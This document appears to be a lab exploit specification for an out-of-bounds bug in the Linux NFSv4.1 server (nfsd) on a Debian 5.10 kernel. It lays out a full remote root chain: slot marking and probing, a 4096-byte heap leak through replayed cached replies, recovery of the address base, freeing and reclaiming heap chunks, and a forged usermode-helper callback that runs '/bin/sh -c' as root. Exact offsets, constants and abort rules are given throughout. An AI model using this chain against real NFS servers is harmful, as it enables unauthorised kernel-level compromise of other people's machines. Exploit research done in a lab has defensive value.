# SPEC2 — CVE-2026-99362 final chain (nfsd NFSv4.1 slot OOB)

Target: `5.10.0-46-cloud-amd64` (Debian `5.10.262-1`), lab in `lab/README.md`.
Interface: NFSv4.1 over TCP/2049 only; nothing below uses a local oracle.
Implementation: `experiments/chain2.py` (`--selftest` = pure logic, 100+ checks, offline).
`[M]` = the lab must still measure this number (see §8).

## 0. Invariants (violating one = wedged VM, not a failed exploit)

I1. The leak victim session V is never destroyed and no successful
    (non-replay) SEQUENCE is ever sent to one of its slots after §1.3: a store
    frees the slot's previous cred (`nfs4state.c:2910-2916`), and every slot
    points at a 14-gid `group_info` we may already have freed.
I2. `cr_group_info` in a *free-path* tag is 0 (`kfree(NULL)`), never
    `GROUP_INFO`: `put_group_info()` does `lock decl` on the RO IDT page and
    oopses (`lab/README.md:175-183`, `nfsd4_sequence_done+0xb4`).
I3. After the first `kfree(A)` the fd of socket X is a live grenade: a freed
    conn keeps `u.list.next` but its `+0x20` becomes the SLUB freepointer, so
    any close of X runs `__list_del_entry_valid()` on garbage (DEBUG_LIST =>
    `ud2`). Abort therefore means *parking* fd X (§6).
I4. No chunk is freed before the window base is known (§2.1): a wrong address
    in `cr_principal` is an arbitrary `kfree`.

## 1. Phase 1 — victim V and its address map

### 1.1 Session and priming (`cachethis=0`)
`V = CREATE_SESSION(C0, maxreqs=42, ca_maxresp_cached=100, ca_maxops=16)`
(`chan()` in `chain2.py`, wire = `nfs2root_final.py:63-70`). 42 slots of
`(100-80)+72 = 92 B` -> kmalloc-96, 42 objects/page (`lab/README.md:119-124`).

Prime every slot i with `SEQ(V, seqid, cachethis=0, slot=i)`, AUTH_UNIX
`uid=5000+i`, `gid=0`, 14 supplemental gids `100+14i+k`.
`cachethis=0` still runs `nfsd4_store_cache_entry()`: flags INITIALIZED, cred
copied, **then** `if (!nfsd4_cache_this(resp)) return;` before the
`read_bytes_from_xdr_buf()` that walks past `sl_data` (`nfs4state.c:2906-2920`).
So priming writes no OOB byte and may be done in any order; it also means
priming cannot repair a *marked* slot (see 1.3). `[M]` confirm with kcore that
priming leaves the successor's bytes untouched.

### 1.2 Discovering `Succ()` with marks (measured, `aimed_inst1*`)
`mark(w)` = `SEQ(V, sl_seqid(w)+1, cachethis=1, slot=w, tag=21 B)`; tag =
`uid=gid=0xFFFFFFFE, gi=GROUP_INFO` (`build_mark`). Measured
(`aimed_inst1_facts.log:5-6`): reply 10067, writer `sl_datalen=68`, 29 bytes
changed in the successor, `Succ(w).sl_seqid := 0x00532700 = MARKSEQ`.
Why safe on a free chunk: the copy is 68 B from w+0x47, i.e. it stops at
`Succ+0x2b`, before the kmalloc-96 freepointer at `Succ+0x30`; and
`uid_eq()` short-circuits `same_creds()` so no pointer is dereferenced.

`probe(k)` = `SEQ(V, MARKSEQ, cachethis=1, slot=k)`: marked -> 10076
(`nfs4state.c:3757-3765`; the false-retry status is returned *before* the
cred compare), clean -> 10063. Replay mismatch stores nothing, so probing is
idempotent. Discovery = 42 marks x 42 probes (~0.1 s measured).

Order matters: marking a writer destroys its successor's cred, so use
`mark_order()` — walk the partial `w -> Succ` map to emit writers in
descending address order, then index order for the rest (measured 31/42 vs
27/42, `aimed_inst1_marker.log:5,17`).

### 1.3 Repairing marked slots (mandatory)
A mark leaves the successor with `gi=GROUP_INFO`, `uid=0xFFFFFFFE` and no
usable anchor. For each marked k with known writer w:
1. `SEQ(V, seqid(w)+1, cachethis=1, slot=w, tag=build_disarm())` — 64 B,
   `gi=0`, `uid=0xFFFFFFFE`, flags 0x0E. Free-path safe (I2) and
   replay-proof.
2. `SEQ(V, cur_seqid(k)+1, cachethis=0, slot=k, AUTH_UNIX(5000+k, 14 gids))`
   — allocates k's real `group_info`; `free_svc_cred(gi=0)` is `kfree(NULL)`.
Then re-prime the never-marked slots the same way (seqid 2) so that all 42
slots carry a distinct 14-gid `group_info`. `[M]` cur_seqid after step 1 is
`arm_seqid(reply)` (§1.4).

### 1.4 Arming and the 4096-byte window
Pick w whose successor is a live slot and whose page still shows 1-4 slot
records: the page offset of Succ is measurable from the re-leak (the slot
records form a 0x60 chain ending at 0xF60), so re-arm another writer of the
same chain until Succ sits 1-4 slots before the page end (`[M]`).
`arm` = `SEQ(V, sl_seqid(w)+1, cachethis=1, slot=w,
tag=build_arm())`: 64 B tag, `uid=gid=0xFFFFFFFF, gi=GROUP_INFO,
sl_datalen=4096, sl_opcnt=1, flags=0x0E`. The cached reply is capped at
`maxresp_cached=100` B and lands at w+0x47 (`TAG_*` mapping), so it fills
`Succ+0`..`Succ+0x4b` and never touches the chunk after Succ.
The armed slot's `sl_seqid` is written by the reply prefix, not by us:
`arm_seqid(status) = MARKSEQ if status == 10067 else 0` (`[M]`; measured
`aimed_inst1_live.log:3`). `replay_seqids()` tries both, a wrong value is a
no-op (`nfs4state.c:3757-3775`).

Replay: `SEQ(V, that_seqid, cachethis=1, slot=Succ, AUTH_NULL)`. AUTH_NULL's
cred is `uid=gid=0xFFFFFFFF, gi=groups_alloc(0)` (`destroy_claude.py:84-95`),
so `same_creds()` matches the forged cred, `replay_matches_cache()` passes and
`nfsd4_replay_cache_entry()` returns `sl_datalen` bytes from `Succ+0x47`.
Window = `[Succ+0x47, Succ+0x47+4096)` = rest of the slot page + 4071 B of the
next physical page. Choose Succ at page offset 0xDE0 (`[M]`): 4 live slot
records stay visible (anchors) and 3623 B of the next page are exposed.

## 2. Phase 2 — the target page

### 2.1 Window base (the only absolute-address source)
`blob[o] = win_base + o`, `win_base = Succ+0x47`. Anchor pair: a visible slot
record carries `cr_group_info = P` (absolute) and its own index i (uid
5000+i); the same `group_info` is visible in the window at offset o and its
gids encode i (`gi_index`). Then `win_base = P - o`; require the slot record
to land on the 0x60 grid of a 4 KiB page (mandatory, it makes one vote
sufficient; prefer ≥2 agreeing votes). `vote_window_base()`; no vote => re-arm
another successor, **never free**. Page boundary `B = 0x1000-(win_base&0xfff)`.

### 2.2 Candidate A (all checks are pure functions of the blob)
`find_target()`: `cb` in `0xffffffffc0..0xd0` (`nfsd.ko+0x2fe10`), `xp`/`ses`
heap, `flags<=3`, `pers == persp == ses+0x98` (singleton `se_conns`),
`nx == pr == xp+0x1e0` (singleton `xpt_users`, `[M]` 0x1d8/0x1e0; the
`pers/persp` singleton may be relaxed to "canonical" if hits are too rare, `[M]`),
`A+0x40` and `A+0x80` fully visible, not conns, and 14-gid group_infos of
ours (`gi_index` returns 0..41), `A+0xC0` inside the window.

### 2.3 Prefer a page we built
From the leaked page take ascending `G0,G0+0x40,G0+0x80` all live group_infos.
`kfree(G0)` through a forged vehicle slot, then `EXCHANGE_ID` + `CREATE_SESSION
(slots=1)` on a **fresh socket X with a fresh client name** (a reused name
gives NFS4ERR_CLID_INUSE): `alloc_conn()` takes the just-freed chunk, so
`A = G0`, `S = G1`, `T = G2` stay live group_infos. Re-leak and re-check
§2.2 (measured adjacency slot-page -> kmalloc-64 page: 10-30 %, `[M]`).
Create all vehicle sessions (`N = 3 + repairs`) **before** this kfree: each
`CREATE_SESSION` allocates a kmalloc-64 conn and would steal the chunk.

## 3. Phase 3 — free + reclaim (one compound, LIFO exact)

Send **one** compound on C0:
`SEQUENCE(C0, ct=0)` + `DESTROY_SESSION(vehicle)` + `OPEN(layout_A)` +
`OPEN(layout_S)` + `OPEN(layout_T)`.
`DESTROY` -> `nfsd4_del_conns()` (frees the vehicle's own conn first, so it
sits *below* our targets on the freelist) -> `free_session_slots()` walks
`se_slots[]` with an **ascending index** and `kfree()`s each forged
`cr_principal`; OPEN -> `alloc_stateowner()` -> `kmemdup(owner,64)` =
kmalloc-64. Same thread/CPU => pure LIFO (`model_d1final.py:684-691`).

Order: the target with the **highest** address must get the **lowest** slot
index, i.e. free T,S,A (descending address, `plan_frees`). Then allocation is
A,S,T (ascending address = ascending OPEN index), measured
`inst2-reclaim.log:44,330`. Targets: T=A+0x80, S=A+0x40, A.

Repair loop (`repair_plan`): re-leak after each batch (`replay` is free), then
for each of A/S/T that does not hold its layout: `kfree(addr)` through a spare
vehicle + one OPEN(layout) in the same compound. Refuse (`abort`) when the
position still holds a **conn** (the forge missed -> a second kfree would be a
double free) or a **group_info** (a freed bait chunk came back). Bounded by
`max_repairs`.

## 4. Phase 4 — trigger

`assert_trigger_ready()` (A links == `xp+0x1e0`, callback == CUMH, flags 0,
`wait==0`, `init==cleanup==data==0`, path/argv/envp/T string exact), then
`shutdown(fd_X, SHUT_WR); close(fd_X)`. nfsd sees EOF -> `svc_delete_xprt()`
-> `call_xpt_users()`: `__list_del_entry_valid(u)` (must see the real
singleton head), `list_del_init(u)`, `callback(u)` =
`call_usermodehelper_exec_work(u=A+0x18)` -> `kernel_thread(
call_usermodehelper_exec_async, u, CLONE_PARENT|SIGCHLD)` ->
`commit_creds(prepare_kernel_cred(0))` -> `kernel_execve("/bin/sh",
["/bin/sh","-c",cmd], {NULL})`. `cmd = b"id>/srv/nfs/shared/r"` (20 B, the
layout_T limit). Proof: `LOOKUP("r")` + `READ` on C0, retry 30 s.

## 5. Why each shape

| choice | reason |
| --- | --- |
| `cachethis=0` priming | no `read_bytes_from_xdr_buf()` => no OOB |
| 21-byte mark | reaches Succ+0x2b, stops before the 0x30 freepointer |
| disarm before re-prime | a marked slot has `gi=GROUP_INFO`; a store would oops |
| re-prime every slot | 27-31/42 slots lose their anchor after discovery |
| arm copy 100 B | `maxresp_cached=100` caps the cached reply; tag[63] still lands |
| one compound | kfree+kmemdup on one CPU => LIFO is exact |
| descending free order | ascending allocation/OPEN order (measured) |
| base vote before free | `cr_principal` is an unconditional `kfree` |
| park fd X on abort | a freed A = DEBUG_LIST `ud2` on any close |

## 6. Abort matrix

| gate | assertion | failure action |
| --- | --- | --- |
| before arming | `w` is a live slot (probe hit) and Succ still shows 1-4 records | re-arm another writer |
| before any free | slide from `vote_slide(blob)`, `assert_slide`, `assert_free_targets` (A conn+singleton, S/T not conns and ours, no slot's `gi` in {A,S,T}) | re-plan / new page |
| before each kfree | target chunk is a spray chunk (`classify_chunk` not conn/group_info) | abort that position |
| before trigger | `assert_trigger_ready` | repair again |
| any time after `kfree(A)` | window base + anchors unchanged (`assert_page_identity`) | abort, **park fd X** (fork a `sleep` holder), exit |
| X holds other conns | `xpt_users` must be singleton | do not close X |

## 7. Constants

| const | value | justification |
| --- | --- | --- |
| `CN_PERS/..PREV` | 0x00/0x08 | `nfsd.ko` `nfsd4_init_conn` +0x324d0; `model_d1final.py:89` |
| `CN_XPRT` | 0x10 | `alloc_conn` +0x2f680; `model_d1final.py:89` |
| `CN_NX/CN_PR` | 0x18/0x20 | `struct svc_xpt_user{list,cb}`; `free_chain.py:93-95` |
| `CN_CB` | 0x28 | `nfsd4_conn_lost` = `nfsd.ko+0x2fe10`; `model_d1final.py:22-25` |
| `CN_SES` | 0x30 | `nfsd4_init_conn`; `model_d1final.py:22` |
| `CN_FLAGS`/`CN_SIZE` | 0x38/0x40 | `model_d1final.py:90`, `free_chain.py:63` |
| `SVCPT_USER_SIZE` | 0x18 | `free_chain.py:100` |
| `SI_*` | 0x20..0x58 | `include/linux/umh.h` v5.10; `free_chain.py:65-76` |
| `CR_*` / `SVC_CRED_SIZE` | 0x00..0x30 / 0x38 | DWARF `nfsd.ko`; `destroy_claude.py:57-59` |
| `SL_SEQID/STATUS/CRED` | 0x00/0x04/0x08 | DWARF; `destroy_claude.py:50-52` |
| `SL_DATALEN/OPCNT/FLAGS/DATA` | 0x40/0x44/0x46/0x47 | idem; `free_chain.py:134-136` |
| `SLOT_SIZE/STRIDE` | 72/0x60 | `maxresp_cached=100` -> 92 B -> kmalloc-96; `lab/README.md:119-124` |
| objects per page | 42 | 4096/96, order-0 slab; `aimed_inst1_marker.log` page dump |
| `SL_FREEPTR` | 0x30 | `aimed_inst1.py:338-348` (mark L<=32 is fp-safe) |
| `C64_FREEPTR` | 0x20 | measured, `inst2-reclaim.log:58` |
| `OOB_BIAS`, `TAG_*` | 7, 1/57/61/63 | `free_chain.py:131-141`, `aimed_inst1_facts.log:6` |
| mark length / copy | 21 / 68 | `aimed_inst1_facts.log:5-6` (L=21 -> 10067) |
| `MARKSEQ` | 0x00532700 | `aimed_inst1.py:37`, facts log |
| `FLAG_ARMED` | 0x0E | `INIT|CACHETHIS|CACHED`; `discover_agent.py:41` |
| arm datalen / copy | 4096 / 100 | `lab/README.md:193-203`; writer `sl_datalen=100` at L=64, `aimed_inst1_facts.log` |
| `GROUP_INFO` | 0xfffffe0000000008 | `nfs2root_final.py:14` (RO IDT page) |
| AUTH_NULL cred | uid=gid=-1, gi kmalloc-8 | `destroy_claude.py:84-95` |
| `XPT_USERS_OFF` | 0x1e0 | measured; `free_chain.py:150-154` (`[M]` 0x1d8) |
| `SE_CONNS_OFF` | 0x98 | `reclaim_agent.py:54`, `model_d1final.py:92` |
| module text range | `c0000000..d0000000` | `model_d1final.py:107` |
| `CUMH_OFF`/`SH_OFF` | 0x9cdc0 / 0x10753d1 | disassembly; `model_d1final.py:103-105` |
| uid/gid bait | uid0=5000, 14 gids, gid0=100 | `reclaim_agent.py:320-330`; `lab/README.md:216-223` |
| errors | 10008/10052/10056/10063/10067/10076 | `discover_agent.py:43-50`, `aimed_inst1.py:40-44` |

## 8. [M] — must be measured on the lab

1. KASLR slide source for the *conn page* (no core-text pointer in a kmalloc-64
   page). Options: an ANCHORS hit in the same 4096-B window (`vote_slide`),
   probability unknown; otherwise the chain has **no** lawful slide and must
   abort. Decide this before anything else.
2. `nx - xp` is 0x1d8 or 0x1e0 (header math vs PoC measurement).
3. `cur_seqid` after a disarm (rule `arm_seqid`, verify with kcore).
4. Succ page offset reproducibility (0xDE0 target; 1-4 visible slots).
5. Slot-page -> kmalloc-64 page adjacency rate (10-30 %) and whether the
   `kfree(gi)+CREATE_SESSION(X)` build lands on the freed chunk (LIFO across
   nfsd threads).
6. `DESTROY+OPENx3` in one compound is accepted and keeps the LIFO order.
7. `cachethis=0` priming really writes no OOB byte (kcore diff).
8. Usable (writer,destination) pairs per vehicle after discovery: measured
   68-74 of 84 slots in `inst2-reclaim.log:34,316`; expect ~30 of 42.

## 9. chain2.py map / wiring

`build_mark`, `build_arm`, `build_disarm`, `build_forge`, `arm_seqid`,
`replay_seqids`, `op_*`/`compound`/`rpc`; `parse_slots`, `gi_index`,
`vote_window_base`, `vote_slide`, `analyse_window`, `find_target`,
`plan_build_page`; `build_layout_A/S/T`, `classify_chunk`, `chunk_matches`;
`plan_frees`, `plan_spray`, `plan_compound`, `repair_plan`, `mark_order`;
`assert_singleton`, `assert_persession`, `assert_conn`, `assert_not_conn`,
`assert_ours_group_info`, `assert_page_identity`, `assert_free_targets`,
`assert_slide`, `assert_trigger_ready`; `simulate_xpt_users`, `simulate_umh`,
`SimWorld`; `--selftest`, `--dry-run blob --base`, `--todo`.

Not wired (see `WIRING_TODO`): real `NFS` client calls, grace/RECLAIM_COMPLETE
polling, the filehandle for OPEN, the vehicle factory, the keeper child for
fd X, and the proof read-back.
